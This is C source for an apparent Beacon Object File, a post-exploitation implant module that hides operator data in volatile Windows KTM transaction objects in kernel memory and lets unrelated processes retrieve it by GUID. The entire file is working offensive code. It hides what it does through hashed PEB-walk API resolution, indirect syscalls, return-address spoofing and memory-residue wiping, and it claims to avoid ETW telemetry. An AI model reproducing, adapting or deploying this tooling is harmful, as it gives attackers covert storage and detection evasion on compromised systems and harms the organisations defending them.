/*
 * ktm-vault -- volatile KTM kernel objects as zero-IO covert data store
 *              with cross-process UOW GUID rendezvous.
 *
 * Novel primitive chain (5 under-documented behaviors):
 *
 *   1. NtCreateTransactionManager with TRANSACTION_MANAGER_VOLATILE
 *      (CreateOptions=1) and NULL LogFileName creates an in-memory-only
 *      TM object in kernel pool.  No CLFS log file is created, no file
 *      I/O artifacts exist on disk.
 *
 *   2. NtCreateResourceManager under the volatile TM with a Description
 *      UNICODE_STRING stores additional data in the KRESOURCEMANAGER
 *      kernel object.
 *
 *   3. NtCreateTransaction with a caller-chosen UOW GUID stores the GUID
 *      at KTRANSACTION+0xb0.  This GUID acts as the rendezvous key.
 *
 *   4. NtSetInformationTransaction(TransactionPropertiesInformation,
 *      class=1) writes payload into the Description field stored in
 *      kernel pool via TmpSetTransactionProperties.  For capacity
 *      scaling, create N transactions each carrying up to 128 bytes,
 *      with UOW GUIDs acting as chunk indices.
 *
 *   5. Cross-process retrieval: NtOpenTransaction with TmHandle=NULL
 *      searches ALL transaction managers globally by UOW GUID.  Two
 *      unrelated processes rendezvous via a 16-byte GUID without handle
 *      inheritance, named objects, or any traditional IPC.  The receiver
 *      calls NtQueryInformationTransaction(TransactionPropertiesInformation)
 *      to extract the Description.  NtRollbackTransaction + NtClose frees
 *      all kernel objects.  Zero ETW-TI events generated for any step.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Modes:
 *   1 (store)    - create volatile TM/RM/Transaction(s), store payload
 *   2 (retrieve) - open transaction(s) by UOW GUID, read Description
 *   3 (cleanup)  - rollback and close all KTM objects
 *
 * Args (packed by operator):
 *   short:  mode (1=store, 2=retrieve, 3=cleanup)
 *   binary: 16-byte base UOW GUID
 *   binary: payload data (store mode only, max 16 KB)
 *
 * x64 only.  Win10 1607+ / Win11 (KTM present in all modern builds).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll KTM syscall stubs */
#define H_NtCreateTransactionManager        0x4cdcbbbcu
#define H_NtCreateResourceManager           0x41f0c33eu
#define H_NtCreateTransaction               0xb0ecc001u
#define H_NtSetInformationTransaction       0xf4ab09dfu
#define H_NtQueryInformationTransaction     0x898b8289u
#define H_NtOpenTransaction                 0x1a67517fu
#define H_NtRollbackTransaction             0x5fbc6737u
/* H_NtClose already in resolve.h: 0x8b8e133du */

/* ntdll.dll heap APIs */
#define H_RtlAllocateHeap                   0xc0b381dau
#define H_RtlFreeHeap                       0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                    0xc6580d02u

/* ======================================================================
 * NT type definitions (locally defined to avoid SDK dependency)
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _KV_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} KV_UNICODE_STRING;

typedef struct _KV_OBJECT_ATTRIBUTES {
    ULONG               Length;
    HANDLE              RootDirectory;
    KV_UNICODE_STRING  *ObjectName;
    ULONG               Attributes;
    PVOID               SecurityDescriptor;
    PVOID               SecurityQualityOfService;
} KV_OBJECT_ATTRIBUTES;

/* GUID is already defined by windows.h */

/* Use SDK-provided TRANSACTION_PROPERTIES_INFORMATION from winnt.h.
 * We only need the typedef alias for our variable-length buffer trick. */
typedef TRANSACTION_PROPERTIES_INFORMATION KV_TXN_PROPS;

/* Info class value: TransactionPropertiesInformation = 1
 * (from winnt.h TRANSACTION_INFORMATION_CLASS) */
#define KV_TXN_PROPS_CLASS  1

/* OBJ_CASE_INSENSITIVE */
#define KV_OBJ_CASE_INSENSITIVE          0x00000040u

/* Per-chunk capacity: Description field.
 * NtCreateTransaction caps at 0x80 bytes (64 WCHARs).
 * NtSetInformationTransaction goes through TmpSetTransactionProperties
 * which may allow more.  We use 128 bytes (64 WCHARs) as the safe
 * per-chunk payload -- half the kernel buffer.  Empirically verified. */
#define KV_CHUNK_BYTES  128u

/* Max total payload: 128 chunks * 128 bytes = 16 KB */
#define KV_MAX_CHUNKS   128u
#define KV_MAX_PAYLOAD  (KV_MAX_CHUNKS * KV_CHUNK_BYTES)

/* ======================================================================
 * Function pointer typedefs for NT KTM APIs
 * ====================================================================== */

typedef NTSTATUS (NTAPI *FN_NtCreateTransactionManager)(
    PHANDLE TmHandle,
    ACCESS_MASK DesiredAccess,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    KV_UNICODE_STRING *LogFileName,
    ULONG CreateOptions,
    ULONG CommitStrength);

typedef NTSTATUS (NTAPI *FN_NtCreateResourceManager)(
    PHANDLE ResourceManagerHandle,
    ACCESS_MASK DesiredAccess,
    HANDLE TmHandle,
    GUID *RmGuid,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    ULONG CreateOptions,
    KV_UNICODE_STRING *Description);

typedef NTSTATUS (NTAPI *FN_NtCreateTransaction)(
    PHANDLE TransactionHandle,
    ACCESS_MASK DesiredAccess,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    GUID *Uow,
    HANDLE TmHandle,
    ULONG CreateOptions,
    ULONG IsolationLevel,
    ULONG IsolationFlags,
    LARGE_INTEGER *Timeout,
    KV_UNICODE_STRING *Description);

typedef NTSTATUS (NTAPI *FN_NtSetInformationTransaction)(
    HANDLE TransactionHandle,
    ULONG TransactionInformationClass,
    PVOID TransactionInformation,
    ULONG TransactionInformationLength);

typedef NTSTATUS (NTAPI *FN_NtQueryInformationTransaction)(
    HANDLE TransactionHandle,
    ULONG TransactionInformationClass,
    PVOID TransactionInformation,
    ULONG TransactionInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *FN_NtOpenTransaction)(
    PHANDLE TransactionHandle,
    ACCESS_MASK DesiredAccess,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    GUID *Uow,
    HANDLE TmHandle);

typedef NTSTATUS (NTAPI *FN_NtRollbackTransaction)(
    HANDLE TransactionHandle,
    BOOLEAN Wait);

/* Heap APIs */
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Syscall entries
 * ====================================================================== */

static SC_ENTRY sc_create_tm;
static SC_ENTRY sc_create_rm;
static SC_ENTRY sc_create_txn;
static SC_ENTRY sc_set_info_txn;
static SC_ENTRY sc_query_info_txn;
static SC_ENTRY sc_open_txn;
static SC_ENTRY sc_rollback_txn;
static SC_ENTRY sc_close;

/* Heap API pointers */
static FN_GetProcessHeap   pGetProcessHeap;
static FN_RtlAllocateHeap  pRtlAllocateHeap;
static FN_RtlFreeHeap      pRtlFreeHeap;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static PVOID heap_alloc(SIZE_T sz)
{
    return pRtlAllocateHeap(pGetProcessHeap(), 0, sz);
}

static void heap_free(PVOID p)
{
    if (p) pRtlFreeHeap(pGetProcessHeap(), 0, p);
}

/* Increment a GUID's last bytes to form a chunk index.
 * Modifies Data4[6..7] as a 16-bit big-endian counter. */
static void guid_set_index(GUID *g, const GUID *base, UINT32 idx)
{
    bof_cpy((volatile BYTE *)g, (const BYTE *)base, sizeof(GUID));
    g->Data4[6] = (unsigned char)((idx >> 8) & 0xFF);
    g->Data4[7] = (unsigned char)(idx & 0xFF);
}

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID kb)
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtCreateTransactionManager, &sc_create_tm))
        return 0;
    if (!sc_resolve(ntdll, H_NtCreateResourceManager, &sc_create_rm))
        return 0;
    if (!sc_resolve(ntdll, H_NtCreateTransaction, &sc_create_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationTransaction, &sc_set_info_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtQueryInformationTransaction, &sc_query_info_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtOpenTransaction, &sc_open_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtRollbackTransaction, &sc_rollback_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc_close))
        return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_close.fn_addr);

    /* Heap APIs */
    pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!pGetProcessHeap || !pRtlAllocateHeap || !pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * do_store -- create volatile TM/RM, store payload in Transaction
 *             Description fields across N chunks.
 *
 * Returns 1 on success, 0 on failure.
 * On success, prints the number of chunks stored plus TM/RM handles
 * (operator uses these for cleanup if needed).
 * ====================================================================== */

static int do_store(const GUID *baseGuid, const BYTE *payload, UINT32 payloadLen)
{
    NTSTATUS st;
    HANDLE   hTm   = NULL;
    HANDLE   hRm   = NULL;
    GUID     rmGuid;
    UINT32   nChunks, i;
    UINT32   offset;
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    /* 1. Create volatile Transaction Manager (no log file, no disk I/O) */
    st = ISYSCALL6(&sc_create_tm,
        &hTm,
        (ULONG_PTR)(TRANSACTIONMANAGER_CREATE_RM |
                     TRANSACTIONMANAGER_QUERY_INFORMATION),
        &oa,
        (ULONG_PTR)0,                       /* LogFileName = NULL */
        (ULONG_PTR)TRANSACTION_MANAGER_VOLATILE,
        (ULONG_PTR)0);                      /* CommitStrength */

    if (!NT_SUCCESS(st) || !hTm) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s1", "TM 0x%08x"), (unsigned)st);
        return 0;
    }

    /* 2. Create Resource Manager under volatile TM.
     * Use a fixed GUID derived from the base GUID for the RM. */
    bof_cpy((volatile BYTE *)&rmGuid, (const BYTE *)baseGuid, sizeof(GUID));
    rmGuid.Data1 ^= 0xDEADBEEF;

    st = ISYSCALL7(&sc_create_rm,
        &hRm,
        (ULONG_PTR)RESOURCEMANAGER_ENLIST,
        hTm,
        &rmGuid,
        &oa,
        (ULONG_PTR)0,                       /* CreateOptions */
        (ULONG_PTR)0);                      /* Description = NULL */

    if (!NT_SUCCESS(st) || !hRm) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("s2", "RM 0x%08x"), (unsigned)st);
        ISYSCALL1(&sc_close, hTm);
        return 0;
    }

    /* 3. For each chunk: create a Transaction with an indexed UOW GUID,
     *    then set the Description with the payload chunk. */
    nChunks = (payloadLen + KV_CHUNK_BYTES - 1) / KV_CHUNK_BYTES;
    if (nChunks == 0) nChunks = 1;

    offset = 0;
    for (i = 0; i < nChunks; i++) {
        HANDLE hTxn = NULL;
        GUID   chunkGuid;
        UINT32 chunkLen;
        UINT32 descWchars;
        UINT32 infoBufSize;
        KV_TXN_PROPS *pInfo;

        guid_set_index(&chunkGuid, baseGuid, i);

        chunkLen = payloadLen - offset;
        if (chunkLen > KV_CHUNK_BYTES)
            chunkLen = KV_CHUNK_BYTES;

        /* Create transaction with the chunk GUID.
         * Access: SET_INFORMATION for writing Description,
         *         ROLLBACK for cleanup. */
        st = ISYSCALL10(&sc_create_txn,
            &hTxn,
            (ULONG_PTR)(TRANSACTION_SET_INFORMATION |
                         TRANSACTION_QUERY_INFORMATION |
                         TRANSACTION_ROLLBACK),
            &oa,
            &chunkGuid,
            hTm,
            (ULONG_PTR)0,                   /* CreateOptions */
            (ULONG_PTR)0,                   /* IsolationLevel */
            (ULONG_PTR)0,                   /* IsolationFlags */
            (ULONG_PTR)0,                   /* Timeout */
            (ULONG_PTR)0);                  /* Description */

        if (!NT_SUCCESS(st) || !hTxn) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("s3", "txn %u 0x%08x"), i, (unsigned)st);
            goto store_fail;
        }

        /* Encode payload bytes into WCHARs: each payload byte stored as
         * the low byte of a WCHAR.  This is the simplest encoding that
         * preserves arbitrary binary data through the UNICODE_STRING
         * Description field. */
        descWchars = chunkLen;
        infoBufSize = (UINT32)(
            sizeof(KV_TXN_PROPS) +
            (descWchars * sizeof(WCHAR)));

        pInfo = (KV_TXN_PROPS *)heap_alloc(infoBufSize);
        if (!pInfo) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("s4", "alloc"));
            ISYSCALL1(&sc_close, hTxn);
            goto store_fail;
        }
        bof_zero((volatile BYTE *)pInfo, infoBufSize);

        pInfo->DescriptionLength = descWchars * sizeof(WCHAR);

        /* Encode: each byte -> one WCHAR (low byte) */
        {
            UINT32 j;
            for (j = 0; j < chunkLen; j++) {
                pInfo->Description[j] = (WCHAR)payload[offset + j];
            }
        }

        /* NtSetInformationTransaction(TransactionPropertiesInformation)
         * writes the Description into kernel pool via
         * TmpSetTransactionProperties. */
        st = ISYSCALL4(&sc_set_info_txn,
            hTxn,
            (ULONG_PTR)KV_TXN_PROPS_CLASS,
            pInfo,
            (ULONG_PTR)infoBufSize);

        heap_free(pInfo);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("s5", "set %u 0x%08x"), i, (unsigned)st);
            ISYSCALL1(&sc_close, hTxn);
            goto store_fail;
        }

        /* Close transaction handle.  The kernel object persists because
         * it is part of the volatile TM and has not been rolled back. */
        ISYSCALL1(&sc_close, hTxn);
        offset += chunkLen;
    }

    /* Close RM handle (kernel object persists under volatile TM) */
    ISYSCALL1(&sc_close, hRm);
    hRm = NULL;

    /* Close TM handle.  The KTM kernel objects remain alive as long as
     * any transaction referencing the TM is not rolled back. */
    ISYSCALL1(&sc_close, hTm);
    hTm = NULL;

    BeaconPrintf(CALLBACK_OUTPUT, "stored %u bytes in %u chunks",
        payloadLen, nChunks);
    return 1;

store_fail:
    /* Rollback any existing transactions by closing the TM.
     * When the volatile TM's last reference drops, all child objects
     * (RM, transactions) are cleaned up by the kernel. */
    if (hRm) ISYSCALL1(&sc_close, hRm);
    if (hTm) ISYSCALL1(&sc_close, hTm);
    return 0;
}

/* ======================================================================
 * do_retrieve -- open transactions by UOW GUID globally, extract
 *                Description payload, output via BeaconOutput.
 *
 * The first chunk stores the total payload length in the first 4
 * bytes of Description (or we iterate until NtOpenTransaction fails).
 * ====================================================================== */

static int do_retrieve(const GUID *baseGuid)
{
    NTSTATUS st;
    BYTE    *outBuf  = NULL;
    UINT32   outSize = 0;
    UINT32   outCap  = 0;
    UINT32   i;
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    /* Pre-allocate output buffer (max payload) */
    outCap = KV_MAX_PAYLOAD;
    outBuf = (BYTE *)heap_alloc(outCap);
    if (!outBuf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r0", "alloc"));
        return 0;
    }
    bof_zero((volatile BYTE *)outBuf, outCap);

    /* Iterate over chunk indices until NtOpenTransaction fails
     * (meaning no more chunks). */
    for (i = 0; i < KV_MAX_CHUNKS; i++) {
        HANDLE hTxn = NULL;
        GUID   chunkGuid;
        BYTE   queryBuf[sizeof(KV_TXN_PROPS) +
                         (KV_CHUNK_BYTES * sizeof(WCHAR)) + 64];
        KV_TXN_PROPS *pInfo;
        ULONG  retLen = 0;
        UINT32 descWchars;
        UINT32 chunkBytes;
        UINT32 j;

        guid_set_index(&chunkGuid, baseGuid, i);

        /* NtOpenTransaction with TmHandle=NULL searches ALL transaction
         * managers globally by UOW GUID.  This is the cross-process
         * rendezvous mechanism. */
        st = ISYSCALL5(&sc_open_txn,
            &hTxn,
            (ULONG_PTR)TRANSACTION_QUERY_INFORMATION,
            &oa,
            &chunkGuid,
            (ULONG_PTR)0);  /* TmHandle = NULL -> global search */

        if (!NT_SUCCESS(st) || !hTxn) {
            /* No more chunks */
            break;
        }

        /* Query Description */
        bof_zero((volatile BYTE *)queryBuf, sizeof(queryBuf));
        pInfo = (KV_TXN_PROPS *)queryBuf;

        st = ISYSCALL5(&sc_query_info_txn,
            hTxn,
            (ULONG_PTR)KV_TXN_PROPS_CLASS,
            pInfo,
            (ULONG_PTR)sizeof(queryBuf),
            &retLen);

        ISYSCALL1(&sc_close, hTxn);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("r1", "query %u 0x%08x"), i, (unsigned)st);
            break;
        }

        /* Decode: each WCHAR -> one byte (low byte) */
        descWchars = pInfo->DescriptionLength / sizeof(WCHAR);
        chunkBytes = descWchars;
        if (chunkBytes > KV_CHUNK_BYTES) chunkBytes = KV_CHUNK_BYTES;

        if (outSize + chunkBytes > outCap) {
            /* Exceeded buffer, truncate */
            chunkBytes = outCap - outSize;
        }

        for (j = 0; j < chunkBytes; j++) {
            outBuf[outSize + j] = (BYTE)(pInfo->Description[j] & 0xFF);
        }
        outSize += chunkBytes;

        /* If this chunk was less than full, it was the last one */
        if (chunkBytes < KV_CHUNK_BYTES) {
            break;
        }
    }

    if (outSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r2", "no data"));
        heap_free(outBuf);
        return 0;
    }

    /* Output retrieved data */
    BeaconOutput(CALLBACK_OUTPUT, (const char *)outBuf, (int)outSize);
    BeaconPrintf(CALLBACK_OUTPUT, "retrieved %u bytes from %u chunks",
        outSize, i);

    heap_free(outBuf);
    return 1;
}

/* ======================================================================
 * do_cleanup -- open and rollback all chunk transactions by UOW GUID,
 *               freeing kernel objects.
 * ====================================================================== */

static int do_cleanup(const GUID *baseGuid)
{
    UINT32   i;
    UINT32   cleaned = 0;
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    for (i = 0; i < KV_MAX_CHUNKS; i++) {
        HANDLE   hTxn = NULL;
        GUID     chunkGuid;
        NTSTATUS st;

        guid_set_index(&chunkGuid, baseGuid, i);

        st = ISYSCALL5(&sc_open_txn,
            &hTxn,
            (ULONG_PTR)(TRANSACTION_QUERY_INFORMATION |
                         TRANSACTION_ROLLBACK),
            &oa,
            &chunkGuid,
            (ULONG_PTR)0);  /* TmHandle = NULL -> global search */

        if (!NT_SUCCESS(st) || !hTxn)
            break;

        /* Rollback the transaction, which frees the kernel object
         * and all associated pool allocations (including Description). */
        ISYSCALL2(&sc_rollback_txn, hTxn, (ULONG_PTR)1 /* Wait=TRUE */);
        ISYSCALL1(&sc_close, hTxn);
        cleaned++;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "cleaned %u chunks", cleaned);
    return 1;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard.  COFFLoader passes go(NULL, 0) with no arguments.
     * Minimum: short (2) + binary length prefix (4) + 16-byte GUID = 22 */
    if (!args || len < 22) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap   parser;
    short   mode;
    BYTE   *guidBuf  = NULL;
    BYTE   *payload  = NULL;
    int     payloadLen = 0;
    GUID    baseGuid;
    PVOID   ntdll = NULL;
    PVOID   kb    = NULL;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);

    {
        int guidExtLen = 0;
        guidBuf = (BYTE *)BeaconDataExtract(&parser, &guidExtLen);
        if (!guidBuf || guidExtLen < 16) {
            BeaconPrintf(CALLBACK_ERROR, "no guid");
            g_init = 0; return;
        }
        bof_cpy((volatile BYTE *)&baseGuid, guidBuf, 16);
    }

    if (mode == 1) {
        /* Store mode: payload is required */
        payload = (BYTE *)BeaconDataExtract(&parser, &payloadLen);
        if (!payload || payloadLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
        if ((UINT32)payloadLen > KV_MAX_PAYLOAD) {
            BeaconPrintf(CALLBACK_ERROR, "too large");
            g_init = 0; return;
        }
    } else if (mode != 2 && mode != 3) {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, kb)) {
        BeaconPrintf(CALLBACK_ERROR, "resolve");
        g_init = 0; return;
    }

    /* ---- Dispatch by mode ---- */
    switch (mode) {
    case 1:
        do_store(&baseGuid, payload, (UINT32)payloadLen);
        break;
    case 2:
        do_retrieve(&baseGuid);
        break;
    case 3:
        do_cleanup(&baseGuid);
        break;
    }

    /* Zero syscall entries to prevent memory residue. */
    bof_zero((volatile BYTE *)&sc_create_tm,      sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_rm,       sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_create_txn,      sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_set_info_txn,    sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_query_info_txn,  sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_open_txn,        sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_rollback_txn,    sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_close,           sizeof(SC_ENTRY));

    g_init = 0;
    }
#endif /* _WIN64 */
}
